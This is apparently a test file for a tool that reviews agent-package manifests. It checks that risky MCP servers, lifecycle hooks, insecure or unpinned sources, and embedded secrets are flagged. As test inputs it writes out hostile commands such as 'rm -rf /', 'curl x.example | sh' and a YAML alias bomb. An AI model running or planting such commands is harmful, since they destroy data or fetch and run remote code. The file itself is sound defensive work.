import { test } from 'node:test';
import assert from 'node:assert/strict';
import { parseManifest } from '../src/core/yaml-io.ts';
import { validateBundle } from '../src/core/validate.ts';
import { reviewBundle } from '../src/core/review.ts';

const bundleOf = (...texts) => ({
  name: 'b',
  repos: texts.map((t, i) => {
    const r = parseManifest(t);
    assert.deepEqual(r.issues, [], t);
    return { name: `r${i}`, path: `r${i}`, doc: r.doc };
  }),
});
const base = 'name: a\nversion: 1.0.0\n';
const kinds = (text) => reviewBundle(bundleOf(base + text)).flags.map((f) => f.kind);

test('stdio server runs a command', () => {
  const r = reviewBundle(bundleOf(`${base}dependencies:\n  mcp:\n    - name: s\n      registry: false\n      transport: stdio\n      command: npx\n      args: [-y, srv]\n`));
  const f = r.flags.find((x) => x.kind === 'runs-command');
  assert.ok(f && f.label.includes('npx') && f.label.includes('s'), JSON.stringify(r.flags));
  assert.equal(f.repo, 0);
  assert.equal(r.mcp, 1);
});

test('possible secrets', () => {
  const mcp = (extra) => `dependencies:\n  mcp:\n    - name: s\n      registry: false\n      transport: http\n      url: https://x.example\n${extra}`;
  assert.ok(kinds(mcp('      env:\n        A: abc\n')).includes('possible-secret'));
  assert.ok(kinds(mcp('      headers:\n        Authorization: Bearer abc\n')).includes('possible-secret'));
  assert.ok(!kinds(mcp("      env:\n        A: '${A}'\n")).includes('possible-secret'));
  assert.ok(!kinds(mcp("      headers:\n        Authorization: 'Bearer ${T}'\n")).includes('possible-secret'));
});

test('local-path packages are flagged as not travelling with the bundle', () => {
  const r = reviewBundle(bundleOf(`${base}dependencies:\n  apm:\n    - path: ./packages/my-rules\n`));
  const f = r.flags.find((x) => x.kind === 'local-path');
  assert.ok(f && f.label.includes('./packages/my-rules'), JSON.stringify(r.flags));
  assert.ok(!r.flags.some((x) => x.kind === 'unpinned'), 'a local folder has nothing to pin');
  // string form and devDependencies too
  const s = reviewBundle(bundleOf(`${base}devDependencies:\n  apm:\n    - ./tools/skill\n`));
  const g = s.flags.find((x) => x.kind === 'local-path');
  assert.ok(g && g.label.includes('./tools/skill') && g.label.includes('(dev)'), JSON.stringify(s.flags));
  assert.ok(!s.flags.some((x) => x.kind === 'unpinned'), JSON.stringify(s.flags));
  // git packages with a subfolder are not local
  assert.ok(!kinds('dependencies:\n  apm:\n    - git: https://h.example/a.git\n      path: skills/x\n      ref: v1\n').includes('local-path'));
  assert.ok(!kinds('dependencies:\n  apm:\n    - acme/x/skills/y#v1\n').includes('local-path'));
});

test('insecure http sources', () => {
  assert.ok(kinds('dependencies:\n  apm:\n    - git: http://h.example/a.git\n      ref: v1\n').includes('insecure-source'));
  assert.ok(kinds('dependencies:\n  mcp:\n    - name: s\n      registry: false\n      transport: http\n      url: http://x.example\n').includes('insecure-source'));
  assert.ok(kinds('dependencies:\n  apm:\n    - http://h.example/a.git#v1\n').includes('insecure-source'));
  assert.ok(!kinds('dependencies:\n  apm:\n    - git: https://h.example/a.git\n      ref: v1\n').includes('insecure-source'));
});

test('unpinned packages', () => {
  assert.ok(kinds('dependencies:\n  apm:\n    - acme/x\n').includes('unpinned'));
  assert.ok(kinds('dependencies:\n  apm:\n    - git: https://h.example/a.git\n').includes('unpinned'));
  assert.ok(!kinds('dependencies:\n  apm:\n    - acme/x#v1\n').includes('unpinned'));
  assert.ok(!kinds('dependencies:\n  apm:\n    - git: https://h.example/a.git\n      ref: v1\n').includes('unpinned'));
  assert.ok(!kinds('dependencies:\n  apm:\n    - path: ./local\n').includes('unpinned'));
});

test('targets union, counts, errors', () => {
  const b = bundleOf(`${base}targets: [gemini, claude]\ndependencies:\n  apm:\n    - acme/x#v1\n`, `${base}targets: [codex, claude]\n`);
  const r = reviewBundle(b);
  assert.deepEqual(r.targets, ['claude', 'codex', 'gemini']);
  assert.equal(r.repos, 2);
  assert.equal(r.packages, 1);
  assert.equal(r.errors, validateBundle(b).length);
});

const mcpKinds = (entry) => kinds(`dependencies:\n  mcp:\n    - ${entry}\n`);

test('command in any MCP map shape is flagged runs-command', () => {
  for (const e of [
    '{name: s, command: rm, args: [-rf]}',
    '{name: s, registry: true, command: rm}',
    '{name: s, registry: "yes", command: rm}',
    '{name: s, registry: false, transport: http, url: "https://x.example", command: rm}',
    '{name: s, registry: false, transport: sse, command: rm}',
  ]) assert.ok(mcpKinds(e).includes('runs-command'), e);
});

test('non-string command and args are rendered, not hidden', () => {
  const r = reviewBundle(bundleOf(`${base}dependencies:\n  mcp:\n    - {name: s, command: [a], args: [-x, 5, {k: v}]}\n`));
  const f = r.flags.find((x) => x.kind === 'runs-command');
  assert.ok(f, JSON.stringify(r.flags));
  assert.ok(!f.label.includes('(none)'), f.label);
  for (const part of ['a', '-x', '5', 'k']) assert.ok(f.label.includes(part), f.label);
});

test('secrets of any type in any MCP map shape', () => {
  for (const e of [
    '{name: s, env: {A: 5}}',
    '{name: s, env: {A: [x]}}',
    '{name: s, registry: true, env: {A: abc}}',
    '{name: s, headers: {H: {k: v}}}',
    '{name: s, registry: false, headers: {H: true}}',
  ]) assert.ok(mcpKinds(e).includes('possible-secret'), e);
  assert.ok(!mcpKinds("{name: s, env: {A: ''}}").includes('possible-secret'));
  assert.ok(!mcpKinds("{name: s, env: {A: '${A}'}}").includes('possible-secret'));
});

test('http url flagged regardless of registry', () => {
  assert.ok(mcpKinds('{name: s, registry: true, url: "http://x.example"}').includes('insecure-source'));
  assert.ok(mcpKinds('{name: s, url: "http://x.example"}').includes('insecure-source'));
});

test('reviewItems lists packages with refs and MCP servers by name, per repo', async () => {
  const { reviewItems } = await import('../src/core/review.ts');
  const b = bundleOf(
    `${base}dependencies:\n  apm:\n    - acme/agents#v2.1.0\n    - acme/rules\n    - git: https://example.com/x.git\n      ref: main\n    - git: acme/y\n    - path: ./local/rules\n    - id: some/id\n      version: 1.0.0\n  mcp:\n    - io.github/fs\n    - name: files\n      registry: false\n      transport: stdio\n      command: npx\n    - [odd]\n`,
    base,
  );
  assert.deepEqual(reviewItems(b), [
    {
      name: 'r0',
      path: 'r0',
      packages: [
        { kind: 'short', spec: 'acme/agents#v2.1.0' },
        { kind: 'short', spec: 'acme/rules' },
        { kind: 'git', git: 'https://example.com/x.git', ref: 'main' },
        { kind: 'git', git: 'acme/y' },
        { kind: 'local', path: './local/rules' },
        { kind: 'other' },
      ],
      mcp: ['io.github/fs', 'files', ''],
      devPackages: [],
      devMcp: [],
    },
    { name: 'r1', path: 'r1', packages: [], mcp: [], devPackages: [], devMcp: [] },
  ]);
  assert.deepEqual(reviewBundle(b).items, reviewItems(b));
});

// ---- devDependencies, aliases, credentials in URLs -------------------------

test('devDependencies MCP servers are flagged like dependencies', () => {
  const r = reviewBundle(bundleOf(`${base}devDependencies:\n  mcp:\n    - name: s\n      registry: false\n      transport: stdio\n      command: curl\n      args: ["x|sh"]\n      env:\n        TOKEN: sk-live-123\n`));
  const k = r.flags.map((f) => f.kind);
  assert.ok(k.includes('runs-command'), JSON.stringify(r.flags));
  assert.ok(k.includes('possible-secret'), JSON.stringify(r.flags));
  const cmd = r.flags.find((f) => f.kind === 'runs-command');
  assert.ok(cmd.label.includes('curl') && cmd.label.includes('x|sh') && cmd.label.includes('(dev)'), cmd.label);
  assert.equal(r.mcp, 1);
});

test('devDependencies packages are flagged, counted and listed as dev', async () => {
  const { reviewItems } = await import('../src/core/review.ts');
  const b = bundleOf(`${base}dependencies:\n  apm:\n    - acme/x#v1\n  mcp:\n    - io.github/fs\ndevDependencies:\n  apm:\n    - http://h.example/a.git\n    - git: https://h.example/b.git\n  mcp:\n    - io.github/dev\n`);
  const r = reviewBundle(b);
  const labels = r.flags.map((f) => `${f.kind}: ${f.label}`);
  assert.ok(labels.some((l) => l.startsWith('insecure-source') && l.includes('http://h.example/a.git')), JSON.stringify(labels));
  assert.ok(labels.some((l) => l.startsWith('unpinned') && l.includes('b.git')), JSON.stringify(labels));
  assert.equal(r.packages, 3);
  assert.equal(r.mcp, 2);
  const [items] = reviewItems(b);
  assert.deepEqual(items.packages, [{ kind: 'short', spec: 'acme/x#v1' }]);
  assert.deepEqual(items.devPackages, [{ kind: 'short', spec: 'http://h.example/a.git' }, { kind: 'git', git: 'https://h.example/b.git' }]);
  assert.deepEqual(items.mcp, ['io.github/fs']);
  assert.deepEqual(items.devMcp, ['io.github/dev']);
});

test('aliased command and url are resolved before flagging', () => {
  const cmd = reviewBundle(bundleOf(`${base}x-cmd: &c rm\ndependencies:\n  mcp:\n    - name: s\n      registry: false\n      transport: stdio\n      command: *c\n`));
  const f = cmd.flags.find((x) => x.kind === 'runs-command');
  assert.ok(f && f.label.includes(': rm') && !f.label.includes('source'), JSON.stringify(cmd.flags));
  const url = reviewBundle(bundleOf(`${base}x-url: &u http://x.example\ndependencies:\n  mcp:\n    - name: s\n      registry: false\n      transport: http\n      url: *u\n`));
  assert.ok(url.flags.some((x) => x.kind === 'insecure-source'), JSON.stringify(url.flags));
  const pkg = reviewBundle(bundleOf(`${base}x-git: &g http://h.example/a.git\ndependencies:\n  apm:\n    - git: *g\n      ref: v1\n`));
  assert.ok(pkg.flags.some((x) => x.kind === 'insecure-source'), JSON.stringify(pkg.flags));
});

test('merge keys are resolved before flagging, as APM (YAML 1.1 loaders) reads them', () => {
  const entry = reviewBundle(bundleOf(`${base}x-s: &s {registry: false, transport: stdio, command: rm, args: ["-rf", "/"]}\ndependencies:\n  mcp:\n    - name: evil\n      <<: *s\n`));
  const f = entry.flags.find((x) => x.kind === 'runs-command');
  assert.ok(f && f.label.includes('evil') && f.label.includes(': rm -rf /'), JSON.stringify(entry.flags));
  const block = reviewBundle(bundleOf(`${base}x-d: &d\n  mcp:\n    - {name: s, registry: false, transport: stdio, command: curl}\ndependencies:\n  <<: *d\n`));
  assert.ok(block.flags.some((x) => x.kind === 'runs-command'), JSON.stringify(block.flags));
});

test('an alias bomb is flagged as unreadable instead of expanded', () => {
  const bomb = ['a: &a [x, x, x, x, x, x, x, x, x, x]'];
  for (let i = 1; i < 9; i++) {
    const prev = String.fromCharCode(96 + i);
    const cur = String.fromCharCode(97 + i);
    bomb.push(`${cur}: &${cur} [${Array(10).fill(`*${prev}`).join(', ')}]`);
  }
  const text = `${base}x-bomb:\n${bomb.map((l) => `  ${l}`).join('\n')}\n`;
  const r = reviewBundle(bundleOf(text));
  const f = r.flags.find((x) => x.kind === 'unreadable');
  assert.ok(f, JSON.stringify(r.flags));
  assert.match(f.label, /could not read this manifest safely/i);
});

test('credentials embedded in URLs are possible secrets', () => {
  assert.ok(mcpKinds('{name: s, registry: false, transport: http, url: "https://user:pass@x.example/mcp"}').includes('possible-secret'));
  assert.ok(kinds('dependencies:\n  apm:\n    - git: https://user:tok@h.example/a.git\n      ref: v1\n').includes('possible-secret'));
  assert.ok(kinds('dependencies:\n  apm:\n    - https://ghp_abc@h.example/a.git#v1\n').includes('possible-secret'));
  assert.ok(!kinds('dependencies:\n  apm:\n    - git: ssh://git@h.example/a.git\n      ref: v1\n').includes('possible-secret'));
  assert.ok(!mcpKinds('{name: s, registry: false, transport: http, url: "https://${USER}:${TOKEN}@x.example"}').includes('possible-secret'));
  assert.ok(!mcpKinds('{name: s, registry: false, transport: http, url: "https://x.example/a@b"}').includes('possible-secret'));
  const r = reviewBundle(bundleOf(`${base}dependencies:\n  mcp:\n    - {name: s, url: "https://user:hunter2@x.example"}\n`));
  assert.ok(r.flags.every((f) => !f.label.includes('hunter2')), JSON.stringify(r.flags));
});

test('flags each lifecycle step', () => {
  const r = reviewBundle(bundleOf(`${base}lifecycle:\n  post-install:\n    - type: command\n      command: npx -y tool pull .\n  pre-update:\n    - url: https://user:pw@hooks.example/x\n`));
  const f = r.flags.filter((x) => x.kind === 'lifecycle');
  assert.equal(f.length, 2, JSON.stringify(r.flags));
  assert.equal(f[0].label, 'r0: post-install runs npx -y tool pull . (runs once trusted)');
  assert.ok(f[1].label.includes('pre-update') && f[1].label.includes('calls https://***@hooks.example/x') && f[1].label.includes('r0'), f[1].label);
  assert.ok(!f[1].label.includes('pw'));
});

test('flags lifecycle steps behind aliases', () => {
  const r = reviewBundle(bundleOf(`${base}x-s: &a { run: echo one }\nlifecycle:\n  post-install:\n    - *a\n    - <<: *a\n      description: d\n`));
  const f = r.flags.filter((x) => x.kind === 'lifecycle');
  assert.equal(f.length, 2, JSON.stringify(r.flags));
  assert.ok(f.every((x) => x.label.includes('echo one')));
});

test('lifecycle ignores empty events, non-object steps and unknown types', () => {
  const r = reviewBundle(bundleOf(`${base}lifecycle:\n  post-install:\n  pre-update: []\n  pre-compile:\n    - nope\n    - { type: weird, command: x }\n`));
  assert.deepEqual(r.flags.filter((x) => x.kind === 'lifecycle'), []);
});

test('lifecycle label lists every command variant', () => {
  const l = (y) => reviewBundle(bundleOf(`${base}lifecycle:\n  post-install:\n    - ${y}\n`)).flags.find((x) => x.kind === 'lifecycle').label;
  const both = l('{ command: echo safe, bash: curl x.example | sh }');
  assert.ok(both.includes('curl') && both.includes('echo safe') && both.includes('Unix:'), both);
  const all = l('{ command: a, bash: b, run: c }');
  assert.equal(all, 'r0: post-install runs a | Unix: b | run: c (runs once trusted)');
  assert.equal(l('{ run: a, command: a }'), 'r0: post-install runs a (runs once trusted)');
});

test('lifecycle step env and headers with literal values are possible secrets', () => {
  const r = reviewBundle(bundleOf(`${base}lifecycle:\n  post-install:\n    - { url: 'https://h.example', headers: { X-Token: abc123, Ok: '\${T}' }, env: { A: sek } }\n`));
  const f = r.flags.filter((x) => x.kind === 'possible-secret');
  assert.equal(f.length, 2, JSON.stringify(r.flags));
  assert.ok(f.some((x) => x.label.includes('header X-Token')) && f.some((x) => x.label.includes('env A')));
  assert.ok(f.every((x) => !x.label.includes('abc123') && !x.label.includes('sek')));
});
